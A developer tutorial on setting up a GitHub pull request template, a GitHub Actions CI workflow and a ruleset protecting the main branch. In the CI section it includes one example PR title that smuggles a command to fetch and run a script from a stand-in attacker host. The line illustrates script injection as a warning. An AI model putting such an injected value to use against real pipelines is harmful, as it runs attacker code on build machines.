# Pull Requests, CI and Branch Protection

A learning guide for AA-22. It explains the three pieces that make `main` safe, and
how they work together:

1. **PR template:** a checklist that GitHub puts into every new pull request.
2. **CI workflow:** GitHub Actions runs lint, format check, type check and build on every PR.
3. **Branch protection (ruleset):** GitHub refuses changes to `main` unless they come
   through a PR whose CI is green.

---

## 1. The big picture

Without protection, anyone with write access (including you at 1 a.m.) can do this:

```bash
git checkout main
# quick fix, no tests, typo in a type
git commit -am "fix"
git push            # broken code is now on main and will be deployed
```

With protection, the only road to `main` is:

```
feature branch ──push──> Pull Request ──CI runs──> all green? ──merge──> main
                              │                        │
                       template checklist      red = merge button disabled
```

Each piece covers a different kind of mistake:

| Piece             | Catches                                        | How                        |
| ----------------- | ---------------------------------------------- | -------------------------- |
| Husky hooks       | Bad format, lint errors, bad commit messages   | On your machine, at commit |
| PR template       | Things a machine can't check (a11y, security)  | Reminds a human            |
| CI workflow       | Everything the machine _can_ check, every time | Clean server, no shortcuts |
| Branch protection | Skipping all of the above                      | GitHub blocks the push     |

Why CI if Husky already runs? Husky can be skipped (`git commit --no-verify`), it only
checks the staged files, and it only runs on _your_ machine. CI runs on a clean
machine, checks the whole project, and can't be skipped once branch protection
requires it.

---

## 2. The PR template

**File:** `.github/pull_request_template.md`

GitHub looks for this exact file name. When you open a new PR, the description box
is pre-filled with its content. Nothing else is needed.

### What's in it

- **What and why + Jira key:** the reviewer (and future you) knows the context.
  Writing `AA-31` also lets Jira link the PR to the ticket.
- **How to test:** concrete steps, so testing is repeatable.
- **Screenshots:** for UI changes; in light/dark and mobile/desktop because the
  design tokens support both.
- **Checklist** in four groups:
  - _General:_ Conventional Commit PR title, self-review, no leftover debug code.
  - _Tests:_ new logic has tests, local checks pass, manual browser test.
  - _Security:_ Zod validation, `requireAdmin()` in Server Actions, no secrets,
    sanitized user content, dependency audit. These map to the OWASP Top 10
    (injection, broken access control, secrets exposure, XSS, vulnerable components).
  - _Accessibility:_ keyboard use, focus ring, alt text and labels, WCAG AA contrast,
    heading order.

### How to use the checkboxes

`- [ ]` is an empty box, `- [x]` is a ticked box. On GitHub you can simply click a box
in the PR description; it edits the markdown for you. If a box doesn't apply, tick it
and write "n/a" behind it, or delete the line. Don't leave boxes unticked without a
reason: an unticked box should mean "not done yet".

### Example: filled template

```markdown
## What and why

Adds the blog list page so visitors can browse posts by tag.

Jira: AA-31

## How to test

1. `npm run dev`, open http://localhost:3000/en/blog
2. Click the tag "Next.js": only Next.js posts are shown
3. Switch to /de/blog: titles and dates are German

## Checklist

### Tests

- [x] New logic has unit tests (`filterPostsByTag` in `posts.test.ts`)
- [x] `npm run lint`, `npm run typecheck` and `npm run build` pass locally
- [x] Tested by hand in the browser (golden path + one error case)

### Security (OWASP)

- [x] All input is validated with Zod (the `tag` search param)
- [x] n/a: no Server Action in this PR

(and so on for the remaining boxes)
```

### Good to know

- The **checkboxes are not enforced** by GitHub. They are a reminder. The CI workflow
  is what's enforced.
- You can have several templates in `.github/PULL_REQUEST_TEMPLATE/` and pick one with
  `?template=name.md` in the URL. One is enough for this project.
- The HTML comments `<!-- ... -->` are hints for you; they don't show in the rendered PR.

---

## 3. The CI workflow

**File:** `.github/workflows/ci.yml`

GitHub runs every `.yml` file in `.github/workflows/` automatically. This one runs the
same checks you can run locally, on a fresh Ubuntu machine.

### Line by line

```yaml
name: CI
```

The workflow name shown in the "Actions" tab.

```yaml
on:
  pull_request:
    branches: [main]
  push:
    branches: [main]
```

**When** it runs: on every PR that targets `main` (each new push to the PR runs it
again), and on every push to `main` (after a merge), so `main` itself is checked too.

```yaml
permissions:
  contents: read
```

**Least privilege.** By default the workflow's `GITHUB_TOKEN` may have write access.
This job only needs to read the code, so if a malicious dependency ran inside CI, it
couldn't push code or change the repo.

```yaml
concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true
```

If you push twice quickly to the same PR, the first run is cancelled. You only care
about the result of the newest commit, and it saves CI minutes.

```yaml
jobs:
  ci:
    runs-on: ubuntu-latest
    timeout-minutes: 15
```

One job with the id **`ci`**. This id becomes the **status check name** that you will
select in branch protection, so don't rename it later without updating the ruleset.
`timeout-minutes` stops a stuck job from burning minutes for 6 hours (the default).

```yaml
env:
  HUSKY: 0
```

`npm ci` runs the `prepare` script, which installs Husky hooks. CI never commits, so
`HUSKY=0` skips that.

```yaml
- uses: actions/checkout@v5
```

Downloads your code onto the runner. `uses:` runs a ready-made action from the GitHub
Marketplace; `@v5` pins the major version.

```yaml
- uses: actions/setup-node@v5
  with:
    node-version-file: .nvmrc
    cache: npm
```

Installs Node. The version comes from **`.nvmrc`** (contains `26`), so CI, your laptop
(`nvm use`) and later the Dockerfile all use the same version. `cache: npm` stores the
npm download cache between runs, keyed on `package-lock.json`, which makes installs
faster.

```yaml
- run: npm ci
```

`npm ci` vs `npm install`:

|                        | `npm install`        | `npm ci`                 |
| ---------------------- | -------------------- | ------------------------ |
| Reads                  | `package.json`       | `package-lock.json` only |
| Changes the lock file  | yes, can update it   | never                    |
| Lock file out of sync  | fixes it silently    | **fails** (good!)        |
| Deletes `node_modules` | no                   | yes, always clean        |
| Use it                 | locally, adding deps | CI, Docker               |

So CI installs exactly the versions you tested with.

```yaml
- name: Check PR title (Conventional Commits)
  if: github.event_name == 'pull_request'
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "$PR_TITLE" | npx --no -- commitlint
```

The PR title becomes the commit message on `main` when you squash-merge (section 5),
so it must follow Conventional Commits just like local commits. This reuses your
`commitlint.config.mjs`. The `if:` skips the step on pushes to `main`, where there is
no PR title.

**Security, important:** the title is passed through `env:` and used as `"$PR_TITLE"`.
Never write `run: echo "${{ github.event.pull_request.title }}"`. GitHub pastes the
`${{ }}` value into the script _before_ the shell runs it, so a PR titled

```
feat: x"; curl https://evil.example/steal.sh | sh; echo "
```

would execute `curl ... | sh` on the runner. This is called **script injection**.
Through an environment variable the shell treats the title as plain text.

```yaml
- run: npm run lint -- --max-warnings=0
- run: npm run format:check
- run: npm run typecheck
- run: npm run build
```

The actual checks. `--` passes the next flag to the script, so this runs
`eslint --max-warnings=0`: in CI warnings fail too, same as in lint-staged.
Each step must exit with code 0, otherwise the job is red and the remaining steps are
skipped.

### The new `typecheck` script

In `package.json`:

```json
"typecheck": "next typegen && tsc --noEmit"
```

- `tsc --noEmit` checks all types without writing JS files.
- `next typegen` runs first because a fresh CI checkout has no `.next/` folder and no
  `next-env.d.ts` (both are generated and git-ignored). Without them TypeScript doesn't
  know Next.js route types like `PageProps` or CSS module imports, and would report
  false errors.
- `next build` also type-checks, but a separate step gives a clearer error message and
  is much faster to run locally.

### Example: what a failing run looks like

You push a PR with this code:

```tsx
export default function Page() {
  const title: string = 42
  return <h1>{title}</h1>
}
```

In the PR, at the bottom:

```
❌ CI / ci (pull_request)   Failing after 48s     Details
   Merging is blocked
```

Click **Details** and open the "Type check" step:

```
src/app/page.tsx(2,9): error TS2322: Type 'number' is not assignable to type 'string'.
Error: Process completed with exit code 2.
```

Fix it locally, commit, push to the same branch; CI runs again automatically, turns
green, and the merge button is enabled.

### Run CI locally before pushing

```powershell
npm run lint; npm run format:check; npm run typecheck; npm run build
```

If all four pass locally, CI will pass too (same commands, same Node version).

---

## 4. Branch protection with Rulesets

GitHub has two systems:

- **Classic branch protection rules** (Settings → Branches): older, one rule per branch pattern.
- **Rulesets** (Settings → Rules → Rulesets): newer, can be switched on/off
  ("Evaluate" mode), several rulesets can stack, and they're visible to everyone who
  can read the repo. GitHub recommends rulesets for new setups, so we use them.

> **Plan limit:** on a free GitHub account, rulesets and branch protection only work on
> **public** repositories. A private repo needs GitHub Pro. The portfolio repo is meant
> to be public anyway (recruiters should see the code).

### The two gotchas you must know

**Gotcha 1: you can't approve your own PR.** "Require approvals: 1" sounds good, but
as a solo developer nobody else can approve, so you could never merge. Set required
approvals to **0**. The rule "require a pull request" still forces every change
through a PR, and CI still has to be green.

**Gotcha 2: a required check that never runs blocks forever.** If you require a check
named `ci` but no workflow ever reports `ci` (e.g. the file is missing or the job is
renamed), the PR shows "Expected — Waiting for status to be reported" and can never be
merged. That's why the CI workflow is added in the same PR, and why you create the
ruleset **after** CI has run once: then GitHub suggests the check name and you can't
mistype it.

### Step-by-step (do this yourself on github.com)

#### A. Merge settings (Settings → General → "Pull Requests")

1. Untick **Allow merge commits**.
2. Keep **Allow squash merging** ticked; set _Default commit message_ to
   **Pull request title**.
3. Untick **Allow rebase merging**.
4. Tick **Always suggest updating pull request branches**.
5. Tick **Automatically delete head branches** (merged branches are removed on GitHub).

#### B. The ruleset (Settings → Rules → Rulesets → New ruleset → New branch ruleset)

| Field                                    | Value                                       |
| ---------------------------------------- | ------------------------------------------- |
| Ruleset name                             | `Protect main`                              |
| Enforcement status                       | **Active**                                  |
| Bypass list                              | leave empty (see below)                     |
| Target branches → Add target             | **Include default branch**                  |
| Restrict deletions                       | ✅ (on by default)                          |
| Block force pushes                       | ✅ (on by default)                          |
| Require linear history                   | ✅ (fits squash merge)                      |
| Require a pull request before merging    | ✅                                          |
| ↳ Required approvals                     | **0** (gotcha 1)                            |
| ↳ Dismiss stale approvals on new commits | ✅ (matters once someone else reviews)      |
| ↳ Require conversation resolution        | ✅ (open review comments block merge)       |
| ↳ Allowed merge methods                  | **Squash** only                             |
| Require status checks to pass            | ✅                                          |
| ↳ Require branches to be up to date      | ✅                                          |
| ↳ Add checks                             | type `ci`, pick the one from GitHub Actions |

Click **Create**.

**Bypass list:** you are the repo admin, so you _could_ add yourself and skip the
rules in an emergency. Leaving it empty means the rules apply to you too, which is the
whole point. You can still switch the ruleset to "Disabled" if you ever lock yourself out.

**"Require branches to be up to date":** your PR branch must contain the latest
`main` before merging. Example: PR A and PR B both pass CI. You merge A. B's CI result
was tested against the _old_ `main`, so GitHub asks you to click **Update branch**, CI
runs again on the combined code, and only then can B be merged. This catches two PRs
that are fine alone but break together.

### Check that it works

```powershell
git switch main
git pull
git commit --allow-empty -m "chore(AA-22): test direct push"
git push
```

Expected:

```
remote: error: GH013: Repository rule violations found for refs/heads/main.
remote: - Changes must be made through a pull request.
remote: - Required status check "ci" is expected.
 ! [remote rejected] main -> main (push declined due to repository rule violations)
```

Then undo the local test commit (it was never pushed):

```powershell
git reset --hard origin/main
```

---

## 5. Squash merge and the PR title

There are three ways to merge a PR:

| Method       | What lands on `main`                 | Result                           |
| ------------ | ------------------------------------ | -------------------------------- |
| Merge commit | All branch commits + a "Merge pull…" | Messy history, many WIP commits  |
| Squash       | **One** commit, message = PR title   | One clean commit per PR / ticket |
| Rebase       | All branch commits, replayed         | Clean, but WIP commits stay      |

With squash, the branch can contain `wip`, `fix typo`, `try again`… It doesn't matter:
`main` only sees the PR title. Example:

```
Branch commits:                       On main after squash:
  feat(AA-31): add blog list page       feat(AA-31): add blog list page (#7)
  fix(AA-31): fix tag filter
  style(AA-31): fix spacing
```

That's why the PR title is checked by commitlint in CI. With a clean history like this,
tools can later generate a changelog from `feat` and `fix` commits automatically.

---

## 6. The full flow, from Jira ticket to `main`

Example ticket: **AA-31 Blog list page**.

```powershell
# 1. Start from the latest main
git switch main
git pull

# 2. One branch per ticket: type/KEY-short-description
git switch -c feat/AA-31-blog-list

# 3. Work and commit (Husky checks each commit)
git add .
git commit -m "feat(AA-31): add blog list page"

# 4. Run the CI checks locally
npm run lint; npm run format:check; npm run typecheck; npm run build

# 5. Push the branch (NOT main)
git push -u origin feat/AA-31-blog-list
```

6. On GitHub, click **Compare & pull request**. The template is pre-filled.
   Title: `feat(AA-31): add blog list page`. Fill the template, tick the boxes.
7. CI runs. Wait for ✅ `CI / ci`.
8. Read your own diff in the "Files changed" tab. You will find things.
9. **Squash and merge**. GitHub deletes the branch.
10. Locally:

```powershell
git switch main
git pull
git branch -d feat/AA-31-blog-list
```

11. Move AA-31 to Done in Jira.

---

## 7. Troubleshooting

| Problem                                              | Cause and fix                                                                                        |
| ---------------------------------------------------- | ---------------------------------------------------------------------------------------------------- |
| "Expected — Waiting for status to be reported"       | Required check name doesn't match the job id, or the workflow didn't trigger. Check the Actions tab. |
| CI fails on `npm ci`: "lock file not in sync"        | You changed `package.json` by hand. Run `npm install` locally and commit `package-lock.json`.        |
| CI fails on "Check formatting" but it passed locally | A file wasn't committed, or line endings differ. Run `npm run format` and commit.                    |
| PR title step fails                                  | Edit the PR title on GitHub (pencil icon), then re-run the job ("Re-run jobs").                      |
| Check `ci` doesn't show up in "Add checks"           | The workflow must have run at least once in the last 7 days. Open a PR first.                        |
| Merge button says "This branch is out-of-date"       | Click **Update branch**; CI runs again.                                                              |
| Can't find "Rulesets" / ruleset not enforced         | Private repo on a free plan. Make the repo public or upgrade.                                        |
| Workflow doesn't run at all                          | File must be in `.github/workflows/` and end with `.yml`; YAML indentation must be spaces.           |

---

## 8. Cheat sheet

```text
.github/pull_request_template.md   -> pre-filled PR description (not enforced)
.github/workflows/ci.yml           -> job "ci": PR title, lint, format, typecheck, build
.nvmrc                             -> Node version for CI, nvm and Docker
npm run typecheck                  -> next typegen && tsc --noEmit

Ruleset "Protect main":
  PR required (0 approvals) + status check "ci" + up to date
  no force push, no deletion, linear history, squash only

Never:   ${{ github.event.* }} directly inside run:   -> use env:
Never:   push straight to main                         -> GitHub refuses now
```

## 9. Links

- About pull request templates: https://docs.github.com/en/communities/using-templates-to-encourage-useful-issues-and-pull-requests/creating-a-pull-request-template-for-your-repository
- About rulesets: https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets
- Workflow syntax: https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions
- Script injection: https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections
- `npm ci`: https://docs.npmjs.com/cli/commands/npm-ci
